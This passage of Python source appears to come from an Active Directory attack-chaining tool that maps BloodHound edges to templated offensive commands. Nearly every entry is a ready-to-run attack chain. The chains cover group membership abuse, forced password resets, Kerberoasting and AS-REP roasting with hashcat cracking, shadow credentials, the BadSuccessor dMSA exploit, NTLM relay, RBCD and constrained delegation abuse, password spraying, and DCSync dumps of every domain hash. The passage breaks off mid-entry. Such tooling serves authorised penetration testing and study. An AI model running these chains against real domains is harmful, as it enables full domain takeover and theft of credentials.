    target_format={'Group': 'cn (e.g. "Domain Admins")'},
    commands={
        'Group': [
            ('add', 'Add yourself (bloodyAD, default Kali)',
             "# {t_sam} = group cn (BH: node -> Properties -> samaccountname; quote if it has spaces)\n"
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add groupMember {t_sam} {attacker}"),
            ('net-rpc', 'ALT: net rpc (Samba, default Kali)',
             "net rpc group addmem '{t_sam}' '{attacker}' -U '{domain}/{attacker}%{password}' -S {dc_ip}"),
            ('nxc', 'ALT: nxc (via LDAP add-member workflow)',
             "# bloodyAD above is the reliable path; nxc groupmembership confirms current members:\n"
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' -M group-mem -o GROUP='{t_sam}'"),
            ('powerview', 'ALT: PowerView (Windows foothold required)',
             INSTALL['PowerView'] + "\n"
             "Add-DomainGroupMember -Identity '{t_sam}' -Members {attacker}"),
            ('refresh-ticket', 'IMPORTANT: Nested groups require fresh Kerberos ticket after joining',
             "impacket-getTGT '{domain}/{attacker}:{password}' -dc-ip {dc_ip}  # new TGT with new group membership"),
            ('verify', 'Verify membership took',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --groups"),
            ('remove', 'CLEANUP: remove yourself from the group',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove groupMember {t_sam} {attacker}\n"
             "# ALT (net rpc): net rpc group delmem '{t_sam}' '{attacker}' -U '{domain}/{attacker}%{password}' -S {dc_ip}"),
        ],
    },
    followup=[
        '-> Domain Admins/Enterprise Admins: DCSync.',
        '-> Backup Operators: reg save SAM/SECURITY on DC.',
        '-> Remote Management Users: evil-winrm.',
        '-> Server/Account Operators: elevated local admin on DC.',
    ],
    notes=['Group memberships are cached in Kerberos tickets - must get new TGT after adding.'],
)

A('AddSelf',
    severity='HIGH', category='ACL abuse',
    description='You can add YOURSELF to a group (WriteMember on self). Identical outcome to AddMember.',
    where_to_find=[
        'BloodHound: "AddSelf" edge from your Owned user onto a Group node.',
        'Target group cn: BloodHound node -> Properties -> samaccountname (quote if spaces).',
    ],
    inputs_needed={'-t': 'Group cn. BloodHound: group node -> Properties -> samaccountname.', '--target-type': 'Group.'},
    target_format={'Group': 'cn (e.g. "Remote Management Users")'},
    commands={
        'Group': [
            ('add-self', 'Add yourself to the group (bloodyAD, default Kali)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add groupMember {t_sam} {attacker}"),
            ('net-rpc', 'ALT: net rpc (Samba, default Kali)',
             "net rpc group addmem '{t_sam}' '{attacker}' -U '{domain}/{attacker}%{password}' -S {dc_ip}"),
            ('refresh-ticket', 'Fresh TGT so the new membership is in your ticket',
             "impacket-getTGT '{domain}/{attacker}:{password}' -dc-ip {dc_ip}"),
            ('remove', 'CLEANUP: remove yourself from the group',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove groupMember {t_sam} {attacker}"),
        ],
    },
    followup=['Same as AddMember - see its followup for what each group buys you.'],
    notes=['AddSelf is just AddMember scoped to your own principal. CLEANUP: remove yourself afterwards (last Option).'],
)

A('AllExtendedRights',
    severity='CRITICAL', category='ACL abuse',
    description='All Extended Rights on a target. On a USER = ForceChangePassword; on the DOMAIN root = '
                'DS-Replication (DCSync); on a computer with LAPS = read ms-Mcs-AdmPwd.',
    where_to_find=['BloodHound: "AllExtendedRights" edge. The target TYPE decides which primitive you get.'],
    inputs_needed={'-t': 'The object you have the right over.', '--target-type': 'User / Domain / Computer.'},
    target_format={'User': 'sAMAccountName', 'Domain': DOMAIN_TARGET_FORMAT, 'Computer': COMPUTER_TARGET_FORMAT},
    commands={
        'User': [
            ('reset-pw', 'On a USER -> reset their password (no old pw needed)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} set password {t_sam} 'Pwned123!'\n"
             "# then: nxc smb {dc_ip} -u {t_sam} -p 'Pwned123!'   (see ForceChangePassword for the full chain)"),
        ],
        'Domain': [
            ('dcsync', 'On the DOMAIN root -> you have the DCSync primitive',
             "impacket-secretsdump '{domain}/{attacker}:{password}'@{dc_ip} -just-dc\n"
             "# see the DCSync attack for -just-dc-user / NTDS specifics"),
        ],
        'Computer': [
            ('read-laps', 'On a LAPS-managed computer -> read the local admin password',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' -M laps\n"
             "# or: bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} get object '{t_sam}' --attr ms-Mcs-AdmPwd,msLAPS-Password"),
            ('use-laps', 'FOLLOW-UP: login as local Administrator with the LAPS password',
             "evil-winrm -i {target_fqdn} -u Administrator -p '<LAPS_PASSWORD>'\n"
             "# dump: impacket-secretsdump 'Administrator:<LAPS_PASSWORD>'@{target_fqdn}"),
        ],
    },
    followup=['Route by target type: User->ForceChangePassword, Domain->DCSync, Computer->ReadLAPSPassword.'],
    notes=['This edge is a wrapper - the three dedicated attacks (ForceChangePassword / DCSync / ReadLAPSPassword) '
           'have the fuller command sets and cleanup steps.'],
)

A('WriteSPN',
    severity='HIGH', category='ACL abuse',
    description='Can write servicePrincipalName -> force Kerberoast.',
    where_to_find=[
        'BloodHound: "GenericWrite" / "WriteSPN" edge on a User node.',
        'LDAP: nxc ldap {dc_ip} -u <you> -p <pass> -M daclread -o TARGET=<target> ACTION=read  (Write-Property on servicePrincipalName).',
        'Target sAMAccountName: BloodHound node -> Properties -> samaccountname.',
    ],
    inputs_needed={
        '-t'  : 'User sAMAccountName. BloodHound: target node -> Properties -> samaccountname.',
        '--target-type': 'User.',
    },
    target_format={'User': 'sAMAccountName'},
    commands={
        'User': [
            ('targeted-kerberoast', 'EASIEST: targetedKerberoast.py sets+roasts+removes the SPN for you',
             INSTALL['targetedKerberoast'] + "\n"
             "python3 targetedKerberoast.py -d '{domain}' -u '{attacker}' -p '{password}' --dc-ip {dc_ip} --request-user {t_sam}\n"
             "# auto-reverts the SPN; add --use-ldaps if it says 'stronger auth required'"),
            ('set-spn', 'MANUAL: set fake SPN (bloodyAD, default Kali)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} set object {t_sam} servicePrincipalName -v 'cifs/pwn'"),
            ('roast', 'Request TGS',
             "impacket-GetUserSPNs '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -request-user {t_sam} -outputfile /tmp/kerb.txt"),
            ('crack', 'Crack',
             "hashcat -m 13100 /tmp/kerb.txt /usr/share/wordlists/rockyou.txt --force"),
            ('cleanup', 'CLEANUP: remove the SPN you added (MUST revert - the account had none)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove object {t_sam} servicePrincipalName -v 'cifs/pwn'\n"
             "# verify it is gone: nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName={t_sam})' --attributes servicePrincipalName"),
        ],
    },
    followup=[
        'You cracked the target user password. USE IT:',
        "  nxc smb <SUBNET>/24 -u {t_sam} -p '<CRACKED_PW>'    # spray -> look for (Pwn3d!)",
        "  evil-winrm -i <HOST> -u {t_sam} -p '<CRACKED_PW>'   # shell on a (Pwn3d!) host",
        'Mark the user Owned in BloodHound and re-run adchain for its outbound edges.',
    ],
    notes=['AES-only accounts (etype 17/18): hashcat -m 19700 (AES256) / -m 19600 (AES128). '
           'If the TGS is AES and uncrackable, pivot to Shadow Credentials instead (no crack needed).',
           'targetedKerberoast.py auto-cleans the SPN; the manual bloodyAD path needs the explicit remove above.'],
)

A('AddKeyCredentialLink',
    severity='CRITICAL', category='ACL abuse / Shadow Credentials',
    description='Write a fake X.509 cert to ms-DS-KeyCredentialLink, auth via PKINIT -> TGT as target.',
    where_to_find=[
        'BloodHound: "AddKeyCredentialLink" / "WriteProperty on KeyCredentialLink" edge.',
        'Triggered also by GenericAll/GenericWrite on User/Computer.',
    ],
    inputs_needed={
        '-t'  : 'User OR Computer sAMAccountName.',
        '--target-type': 'User or Computer.',
    },
    target_format={
        'User'     : 'sAMAccountName',
        'Computer' : COMPUTER_TARGET_FORMAT,
    },
    commands={
        'any': [
            ('certipy-ad', 'PRIMARY: certipy-ad shadow auto (one shot, auto-cleanup, default Kali)',
             "# {t_sam} = target sAMAccountName (BH: node -> Properties -> samaccountname; computers end in $)\n"
             "certipy-ad shadow auto -u {attacker}@{domain} -p '{password}' -account {t_sam} -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# -ns {dc_ip} avoids 'DNS operation timed out' over VPN. Prints NT hash + .ccache, restores the key automatically."),
            ('pywhisker-add', 'ALT: pywhisker add (manual cleanup - note the DeviceID)',
             INSTALL['pywhisker'] + "\n"
             "python3 pywhisker.py -d {domain} -u {attacker} -p '{password}' --dc-ip {dc_ip} --target '{t_sam}' --action add --filename /tmp/{t_sam_clean}_cert"),
            ('gettgtpkinit', 'Use PFX to get target TGT (PKINITtools)',
             INSTALL['PKINITtools'] + "\n"
             "python3 gettgtpkinit.py -cert-pfx <PFX_FILE> -pfx-pass '<PFX_PASS>' {domain}/{t_sam_clean} /tmp/{t_sam_clean}.ccache"),
            ('ntlm-hash', 'OPTIONAL: convert to NTLM hash via U2U (PKINITtools)',
             "export KRB5CCNAME=/tmp/{t_sam_clean}.ccache\n"
             "python3 getnthash.py -key <AS_REP_KEY> {domain}/{t_sam_clean}   # <AS_REP_KEY> printed by gettgtpkinit"),
            ('shell', 'Use TGT',
             "export KRB5CCNAME=/tmp/{t_sam_clean}.ccache\n"
             "impacket-wmiexec -k -no-pass {domain}/{t_sam_clean}@{target_fqdn}"),
            ('cleanup', 'CLEANUP: remove the key credential you planted',
             "# certipy-ad shadow auto cleans up AUTOMATICALLY. pywhisker does NOT - remove it manually:\n"
             "# <DEVICE_ID> is the GUID printed by pywhisker --action add (or list it first: --action list)\n"
             "python3 pywhisker.py -d {domain} -u {attacker} -p '{password}' --dc-ip {dc_ip} --target '{t_sam}' --action remove --device-id <DEVICE_ID>\n"
             "# verify zero key creds remain: certipy-ad shadow list -u {attacker}@{domain} -p '{password}' -account {t_sam} -dc-ip {dc_ip} -ns {dc_ip}"),
        ],
    },
    followup=[
        'If computer target with LAPS: read ms-Mcs-AdmPwd now.',
        'Target TGT = full user context on domain.',
    ],
    notes=['Needs PKINIT (default on 2016+, needs AD CS or a PKINIT-capable KDC). Also called "Whisker attack".',
           'certipy-ad shadow auto auto-reverts the KeyCredentialLink; pywhisker requires a manual --action remove.',
           'Clock skew breaks PKINIT auth: sudo ntpdate {dc_ip} (or sudo rdate -n {dc_ip}) first.'],
)

A('WriteGPLink',
    severity='HIGH', category='GPO abuse',
    description='Link a controlled GPO to an OU/Site -> malicious policy applied.',
    where_to_find=['BloodHound: "WriteGPLink" edge.'],
    inputs_needed={
        '-t'  : 'OU or Site DN.',
        '--target-type': 'OU.',
        '--extra': 'gpo-id=<GUID of GPO you control>',
    },
    target_format={'OU': 'DN (BloodHound: OU node -> Properties -> distinguishedname)'},
    commands={
        'OU': [
            ('link', 'Link your malicious GPO to the OU (bloodyAD, default Kali)',
             "# {t_dn} = OU DN (BH: OU node -> Properties -> distinguishedname)\n"
             "# {gpo_id} = GUID of a GPO you already CONTROL (pass --extra gpo-id=<GUID>);\n"
             "#            from BH: GPO node -> Properties -> distinguishedname -> CN={{GUID}}\n"
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add gpLink '{t_dn}' '{gpo_id}' -f 1"),
            ('trigger', 'FOLLOW-UP: force gpupdate on target (or wait for refresh)',
             "# On any machine under the OU: gpupdate /force\n"
             "# Refresh timing if you cannot force it: DCs ~5 min, member hosts 90 min (+0-30 random)"),
            ('cleanup', 'CLEANUP: unlink the GPO from the OU (revert the gpLink you added)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove gpLink '{t_dn}' '{gpo_id}'\n"
             "# verify: nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(distinguishedName={t_dn})' --attributes gPLink\n"
             "# ALSO revert whatever the controlled GPO did (see the GPO attack --cleanup / delete tmp_svc)."),
        ],
    },
    followup=['Need control of a GPO first (chain from GenericAll on GPO).',
              'After the task fires: METHOD A -> local admin (-use-vss dump); METHOD B -> Domain Admin (-just-dc). See GPO attack.'],
    notes=['The linked GPO only applies to machines/users UNDER that OU - pick an OU with the targets you want.',
           'Two reverts required: unlink the gpLink (above) AND undo the GPO payload itself.'],
)

A('WriteAccountRestrictions',
    severity='HIGH', category='ACL abuse',
    description='Write userAccountControl -> set DONT_REQ_PREAUTH (ASREPRoast self) or remove DISABLED.',
    where_to_find=['BloodHound: "WriteAccountRestrictions" edge.'],
    inputs_needed={'standard': 'User target.'},
    target_format={'User': 'sAMAccountName'},
    commands={
        'User': [
            ('set-dontreq', 'Set DONT_REQ_PREAUTH',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add uac {t_sam} -f DONT_REQ_PREAUTH"),
            ('asreproast', 'Roast',
             "impacket-GetNPUsers '{domain}/' -usersfile <(echo {t_sam}) -no-pass -dc-ip {dc_ip} -format hashcat -outputfile /tmp/asrep.txt"),
            ('crack', 'Crack',
             "hashcat -m 18200 /tmp/asrep.txt /usr/share/wordlists/rockyou.txt --force"),
            ('cleanup', 'Remove flag',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove uac {t_sam} -f DONT_REQ_PREAUTH"),
        ],
    },
    followup=[
        'You cracked the target user password. USE IT:',
        "  nxc smb <SUBNET>/24 -u {t_sam} -p '<CRACKED_PW>'    # spray -> look for (Pwn3d!)",
        "  evil-winrm -i <HOST> -u {t_sam} -p '<CRACKED_PW>'   # shell on a (Pwn3d!) host",
        'Mark the user Owned in BloodHound and re-run adchain for its outbound edges.',
    ],
    notes=['MUST revert the DONT_REQ_PREAUTH flag (see cleanup Option) — the account did not have this flag before.',
           'WriteAccountRestrictions can also CLEAR ACCOUNTDISABLE (re-enable a disabled account). '
           'If you re-enable an account, note which one and disable it again after exploitation.',
           'PASSWORD_EXPIRED flag can also be cleared if the account has an expired-but-known password.'],
)


# ======================================================================
#  v4.3 ADDITIONS: ShadowCredentials (first-class) + BadSuccessor
# ======================================================================

A('ShadowCredentials',
    severity='CRITICAL', category='ACL abuse',
    description='Shadow Credentials (ms-DS-KeyCredentialLink) - add a PKINIT key credential on a target you can WRITE, then auth as that target via PKINIT -> NT hash + TGT. Needs AD CS or any PKINIT-capable KDC. Zero crack, zero knowing their password.',
    where_to_find=[
        'BloodHound: "AddKeyCredentialLink" edge, OR any write on target (GenericWrite / GenericAll / WriteOwner).',
        'Confirm AD CS exists: `certipy-ad find -u <you>@<dom> -p <pass> -dc-ip <dc> -stdout | grep -i "certificate authorit"`',
        'Prereq check: KerberosAuthentication template enabled on CA (PKINIT support).',
    ],
    inputs_needed={
        '-s <attacker>' : 'sAMAccountName you control (must have write access to the target).',
        '-t <target>'   : 'The user or computer whose hash you want (sAMAccountName).',
        '--target-type' : 'User or Computer.',
        '-d <domain>'   : 'FQDN.',
        '--dc-ip'       : 'DC IP (also the CA DC in most cases).',
        '-p / -H'       : 'Attacker password OR NT hash.',
    },
    target_format={
        'User'     : 'sAMAccountName (e.g. M.WHITE)',
        'Computer' : COMPUTER_TARGET_FORMAT,
    },
    commands={
        'User': [
            ('certipy-ad', 'PRIMARY: certipy-ad shadow auto (full chain + auto-cleanup)',
             "certipy-ad shadow auto -u {attacker}@{domain} -p '{password}' -account {t_sam} -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# OUTPUT contains: 'NT hash for \\'{t_sam}\\': aad3b435...:<NT_HASH>'\n"
             "# OUTPUT contains: 'Saving credential cache to \\'{t_sam}.ccache\\'' (reusable Kerberos ticket)\n"
             "# Cleanup is AUTOMATIC: '[*] Restoring the old Key Credentials for ...'"),
            ('nxc-add-keycred', 'ALTERNATIVE: nxc ldap -M add_computer / set-password workaround',
             "# nxc does NOT currently ship an add-keycred module as of 2026-10\n"
             "# Use certipy-ad above, OR pywhisker below"),
            ('pywhisker', 'ALTERNATIVE: pywhisker (manual cleanup required)',
             "git clone https://github.com/ShutdownRepo/pywhisker && cd pywhisker\n"
             "python3 pywhisker.py -d {domain} -u {attacker} -p '{password}' --dc-ip {dc_ip} --target {t_sam} --action add --filename /tmp/{t_sam}_cert\n"
             "# Note the DeviceID in output. Then auth with the generated PFX:\n"
             "certipy-ad auth -pfx /tmp/{t_sam}_cert.pfx -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# CLEANUP (manual):\n"
             "python3 pywhisker.py -d {domain} -u {attacker} -p '{password}' --dc-ip {dc_ip} --target {t_sam} --action remove --device-id <DEVICE_ID>"),
            ('bloodyAD', 'ALTERNATIVE: bloodyAD raw (set msDS-KeyCredentialLink)',
             "# bloodyAD doesn't ship a dedicated shadow-cred shortcut; use certipy-ad.\n"
             "# For reference, raw ACE grant that enables shadow-cred:\n"
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add genericAll {t_sam} {attacker}"),
            ('ntlmrelayx', 'ALTERNATIVE: NTLM relay to LDAPS with --shadow-credentials (needs coercion)',
             "# Terminal 1: start the relay listener\n"
             "sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --shadow-credentials --shadow-target '{t_sam}' -smb2support\n"
             "# Terminal 2: coerce auth from a target with Owned write\n"
             "# (PetitPotam / DFSCoerce / PrinterBug — see Coercion attacks)"),
        ],
        'Computer': [
            ('certipy-ad', 'PRIMARY: certipy-ad shadow auto on computer account',
             "certipy-ad shadow auto -u {attacker}@{domain} -p '{password}' -account {t_sam} -dc-ip {dc_ip} -ns {dc_ip}\n"
             "# OUTPUT: 'NT hash for \\'{t_sam}\\': aad3b435...:<MACHINE_NT>' + '{t_sam_clean}.ccache' for Kerberos path"),
            ('dc-dcsync', 'IF the target IS a Domain Controller: its machine account has GetChangesAll -> DCSync directly',
             "# DC machine accounts (DC01$, DC02$) are in the Domain Controllers group -> they can DCSync by default.\n"
             "# DCSync AS the machine account (NOT your user), using the <MACHINE_NT> certipy just printed:\n"
             "impacket-secretsdump '{domain}/{t_sam}@{dc_ip}' -hashes ':<MACHINE_NT>' -just-dc -dc-ip {dc_ip} -outputfile /tmp/ntds\n"
             "#   (-just-dc-user {domain}/krbtgt  to grab only krbtgt for a Golden Ticket)\n"
             "# -> dumps krbtgt + Administrator + every hash. Then PtH as Administrator:\n"
             "impacket-wmiexec -hashes ':<ADMIN_NT_FROM_DUMP>' '{domain}/Administrator@{dc_ip}'"),
            ('pywhisker', 'ALTERNATIVE: pywhisker',
             "python3 pywhisker.py -d {domain} -u {attacker} -p '{password}' --dc-ip {dc_ip} --target '{t_sam}' --action add --filename /tmp/{t_sam_clean}_cert"),
            ('ntlmrelayx', 'ALTERNATIVE: NTLM relay to LDAPS',
             "sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --shadow-credentials --shadow-target '{t_sam}' -smb2support"),
        ],
    },
    followup=[
        '1. The NT hash + .ccache ARE both printed by certipy-ad shadow auto.',
        '2. NEXT: PtH spray with the NT hash — see --complete flag for the full chain.',
        '3. OR use Kerberos path: `export KRB5CCNAME={t_sam}.ccache ; nxc smb <host> -u {t_sam} -k --use-kcache`.',
        '4. CLEANUP: certipy-ad shadow auto handles it automatically; pywhisker needs manual --action remove.',
    ],
    notes=[
        'MERGE EXPLICIT with GenericWrite / GenericAll / AddKeyCredentialLink: any of those edges on the target lets you run this.',
        'PREREQ: AD CS must have KerberosAuthentication template enabled (default on fresh ADCS deployments).',
        'If "No identities found in this certificate" shows but hash IS extracted — ignore, that is a known certipy-ad informational line.',
        'certipy-ad v5+ renamed the binary from `certipy` to `certipy-ad` (v4 users: both work; prefer `certipy-ad`).',
        'invalidCredentials / "KDC has no support for encryption type" from certipy shadow or pywhisker is often '
        'NOT a bad password: it is LDAPS/channel-binding. Retry with -scheme ldaps (certipy) or --use-ldaps '
        '(pywhisker); if channel binding is enforced, get a TGT first and use -k instead of password auth.',
        'Clock skew > 5 min breaks PKINIT with KRB_AP_ERR_SKEW: sudo ntpdate {dc_ip} first.',
    ],
)


A('BadSuccessor',
    severity='CRITICAL', category='ACL abuse',
    description='CVE-2025-53779 - abuse Delegated Managed Service Accounts (dMSA) on Server 2025 DCs. If you have CreateChild on any OU, create a dMSA linked to any target user (e.g. Administrator), then S4U2self returns their KerberosEncryptedData - full compromise of the target. Public PoC: R8Sec/BadSuccessor.',
    where_to_find=[
        'DC OS must be Windows Server 2025 (Build 26100+). Confirm: `nxc smb <DC_IP> -u <you> -p <pass>` — look at the OS banner.',
        'Attacker needs CreateChild (or GenericAll with CreateChild inheritance) on any OU in the domain.',
        'BloodHound: look for "CreateChild"-like edges from Owned principals to OU nodes.',
        'Enum: `nxc ldap <DC_IP> -u <you> -p <pass> --query "(objectCategory=organizationalUnit)" --attributes "distinguishedName,nTSecurityDescriptor"`',
    ],
    inputs_needed={
        '-s <attacker>' : 'Your low-priv user WITH CreateChild on an OU.',
        '-t <target>'   : 'The user you want to compromise (sAMAccountName). Usually Administrator.',
        '--target-type' : 'User (the dMSA will impersonate this user).',
        '-d <domain>'   : 'FQDN.',
        '--dc-ip'       : 'DC IP (must be Server 2025).',
        '-p / -H'       : 'Attacker password or NT hash.',
        '--extra ou_dn=<DN>'  : 'The OU where you have CreateChild. Required.',
        '--extra dmsa_name=<NAME>'  : "Chosen name for the new dMSA (e.g. HPIVOT_DMSA$). Optional.",
    },
    target_format={
        'User' : 'sAMAccountName of the account you want to compromise (e.g. Administrator)',
    },
    commands={
        'User': [
            ('badsuccessor-poc', 'PRIMARY: R8Sec/BadSuccessor PoC (end-to-end chain)',
             "# Install:\n"
             "git clone https://github.com/R8Sec/BadSuccessor && cd BadSuccessor\n"
             "pip install -r requirements.txt\n"
             "# Execute:\n"
             "python3 BadSuccessor.py \\\n"
             "    -u '{attacker}@{domain}' -p '{password}' \\\n"
             "    -ou '{ou_dn}' \\\n"
             "    -dmsa '{dmsa_name}' \\\n"
             "    -target '{t_sam}' \\\n"
             "    -dc-ip {dc_ip}\n"
             "# OUTPUT: Kerberos ccache for {t_sam} impersonation via dMSA S4U2self\n"
             "# OUTPUT location: {t_sam}.ccache in current dir"),
            ('verify-server2025', 'Prereq: confirm DC is Server 2025 Build 26100+',
             "nxc smb {dc_ip} -u {attacker} -p '{password}'\n"
             "# Look for: Windows Server 2025 Build 26100 (name:DC01) (domain:{domain})\n"
             "# If NOT Server 2025 -> BadSuccessor does not apply, pick another ACL path"),
            ('verify-createchild', 'Prereq: enumerate CreateChild rights on OUs',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' \\\n"
             "    --query '(objectCategory=organizationalUnit)' \\\n"
             "    --attributes 'distinguishedName,nTSecurityDescriptor'\n"
             "# Alternative — BloodHound CE custom cypher:\n"
             "# MATCH p=(u {{owned:true}})-[r:GenericAll|GenericWrite|CreateChild]->(ou:OU) RETURN p"),
            ('post-use-ccache', 'FOLLOW-UP: use the generated ccache as the target user',
             "export KRB5CCNAME=$(pwd)/{t_sam}.ccache\n"
             "# full DCSync as compromised user:\n"
             "impacket-secretsdump -k -no-pass -dc-ip {dc_ip} {domain}/{t_sam}@{dc_fqdn}\n"
             "# OR SMB shell as target:\n"
             "impacket-psexec -k -no-pass -dc-ip {dc_ip} {t_sam}@{dc_fqdn}"),
            ('cleanup', 'CLEANUP: delete the dMSA you created',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} \\\n"
             "    remove object '{dmsa_name},{ou_dn}'"),
        ],
    },
    followup=[
        '1. If the dMSA creation fails with "Access denied" -> you do NOT have CreateChild on that OU. Pick another OU.',
        '2. If BadSuccessor finishes but ccache does not auth -> clock skew. Run `sudo rdate -n <DC_IP>` and retry.',
        '3. After successful compromise -> use --complete flag to see every follow-up path (DCSync, lateral, etc.).',
        '4. CLEANUP OBLIGATORIU: delete the dMSA you created (last Option).',
    ],
    notes=[
        'Patched by Microsoft August 2025. Only vulnerable on UNPATCHED Server 2025 DCs.',
        'The attack creates a dMSA object - DOCUMENT the exact object name created (used for cleanup).',
        'Public PoC: https://github.com/R8Sec/BadSuccessor . Reference only — not auto-exploit.',
        'Alternative: Akamai BadSuccessor from https://github.com/akamai/BadSuccessor-Checker (detection only).',
    ],
)


# -------------------- CATEGORY 2: DELEGATION --------------------------

A('AllowedToAct',
    severity='CRITICAL', category='Delegation / RBCD',
    description='Resource-Based Constrained Delegation -> impersonate anyone to target.',
    where_to_find=[
        'BloodHound: "AllowedToAct" edge to a Computer.',
        'LDAP: msDS-AllowedToActOnBehalfOfOtherIdentity has your SID.',
    ],
    inputs_needed={
        '-t'  : 'Computer sAMAccountName$.',
        '--target-type': 'Computer.',
        '--extra': 'controlled-computer=<name$>  (if you dont have one, use MAQ)',
    },
    target_format={'Computer': COMPUTER_TARGET_FORMAT},
    commands={
        'Computer': [
            ('precheck-maq', 'If no controlled computer, create one (MachineAccountQuota). Check MAQ: nxc ldap ... -M maq',
             "impacket-addcomputer '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -computer-name 'ATTACKER$' -computer-pass 'Attack123!'"),
            ('write-rbcd', 'Write RBCD attribute (msDS-AllowedToActOnBehalfOfOtherIdentity on the target)',
             "# {t_sam} = target computer (BH: Computer node -> Properties -> samaccountname, ends in $)\n"
             "impacket-rbcd '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -action write -delegate-to '{t_sam}' -delegate-from 'ATTACKER$'\n"
             "# ALT (default Kali): bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add rbcd {t_sam} ATTACKER$"),
            ('getST', 'Request ST as Administrator',
             "impacket-getST -spn 'cifs/{target_fqdn}' -impersonate Administrator '{domain}/ATTACKER$:Attack123!' -dc-ip {dc_ip}\n"
             "# getST WRITES the ticket to ./Administrator@cifs_{target_fqdn}@{domain_upper}.ccache\n"
             "#   (format: <impersonated>@<spn-with-/-as-_>@<REALM>.ccache) -> that exact name is the export below."),
            ('shell', 'Shell as Admin via Kerberos (export the EXACT ccache getST just wrote)',
             "export KRB5CCNAME=Administrator@cifs_{target_fqdn}@{domain_upper}.ccache\n"
             "impacket-wmiexec -k -no-pass -dc-ip {dc_ip} Administrator@{target_fqdn}"),
            ('cleanup', 'CLEANUP: flush the RBCD attribute AND delete any computer you created',
             "impacket-rbcd '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -action flush -delegate-to '{t_sam}'\n"
             "# if you created ATTACKER$ via MAQ, delete it too:\n"
             "impacket-addcomputer '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -computer-name 'ATTACKER$' -delete"),
        ],
    },
    followup=[
        'Admin on {target_fqdn} -> secretsdump local SAM/LSA.',
        'If target IS the DC -> game over.',
    ],
    notes=[
        'MachineAccountQuota (MAQ) default = 10. Any user can add 10 computers.',
        'Check MAQ: nxc ldap -M maq.',
        'If MAQ=0, use Shadow Creds on an existing computer you control.',
    ],
)

A('AllowedToDelegate',
    severity='HIGH', category='Delegation / Constrained',
    description='Constrained Delegation -> impersonate anyone to specific SPNs (S4U2self + S4U2proxy).',
    where_to_find=[
        'BloodHound: "AllowedToDelegate" edge from Principal to Target SPN.',
        'LDAP: msDS-AllowedToDelegateTo on principal lists SPNs.',
    ],
    inputs_needed={
        '-s'  : 'The PRINCIPAL with delegation (you need its creds).',
        '-t'  : 'An allowed SPN.',
    },
    target_format={'any': 'SPN format (e.g. cifs/DC01.sern.local)'},
    commands={
        'any': [
            ('enum-spns', 'STEP 0: List which SPNs this principal can delegate to',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName={attacker})' --attributes msDS-AllowedToDelegateTo\n"
             "# BH: node -> Properties -> msDS-AllowedToDelegateTo (or \"Allowed To Delegate\" section)"),
            ('getST', 'STEP 1: Request ST as Administrator for allowed SPN (S4U2self + S4U2proxy)',
             "# {target} = an SPN from the list above (e.g. cifs/DC01.sern.local)\n"
             "impacket-getST -spn '{target}' -impersonate Administrator '{domain}/{attacker}:{password}' -dc-ip {dc_ip}"),
            ('getST-pth', 'ALT: getST with NT hash (no cleartext password)',
             "impacket-getST -spn '{target}' -impersonate Administrator -hashes :<NT_HASH> '{domain}/{attacker}' -dc-ip {dc_ip}"),
            ('getST-altservice', 'ALT: Swap service class (S4U2proxy trick: cifs->host->http->ldap)',
             "impacket-getST -spn '{target}' -altservice 'cifs,host,http,ldap' -impersonate Administrator '{domain}/{attacker}:{password}' -dc-ip {dc_ip}\n"
             "# -altservice requests tickets for MULTIPLE services in one shot: cifs (SMB), host (WinRM), http (web), ldap (DCSync on DC)"),
            ('getST-forwardable', 'If TrustedToAuthForDelegation=False: get a forwardable TGT first',
             "# When the principal does NOT have TrustedToAuthForDelegation (S4U2self returns non-forwardable):\n"
             "# Option A: use RBCD on a host you control to get a forwardable ST, then S4U2proxy:\n"
             "impacket-getST -spn 'cifs/<CONTROLLED_HOST>' -impersonate Administrator '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -force-forwardable\n"
             "# Option B: -force-forwardable flag in impacket 0.11+ forces the forwarded bit in the ticket"),
            ('shell-smb', 'STEP 2a: Use CIFS ticket for SMB shell',
             "export KRB5CCNAME=Administrator@cifs_*.ccache    # or the exact filename getST printed\n"
             "impacket-psexec -k -no-pass -dc-ip {dc_ip} Administrator@<TARGET_HOST_FQDN>\n"
             "impacket-wmiexec -k -no-pass -dc-ip {dc_ip} Administrator@<TARGET_HOST_FQDN>"),
            ('shell-dcsync', 'STEP 2b: Use LDAP ticket on DC for DCSync',
             "export KRB5CCNAME=Administrator@ldap_*.ccache\n"
             "impacket-secretsdump -k -no-pass -dc-ip {dc_ip} {domain}/Administrator@<DC_FQDN> -just-dc"),
            ('rubeus', 'ALT: Windows foothold (Rubeus S4U chain)',
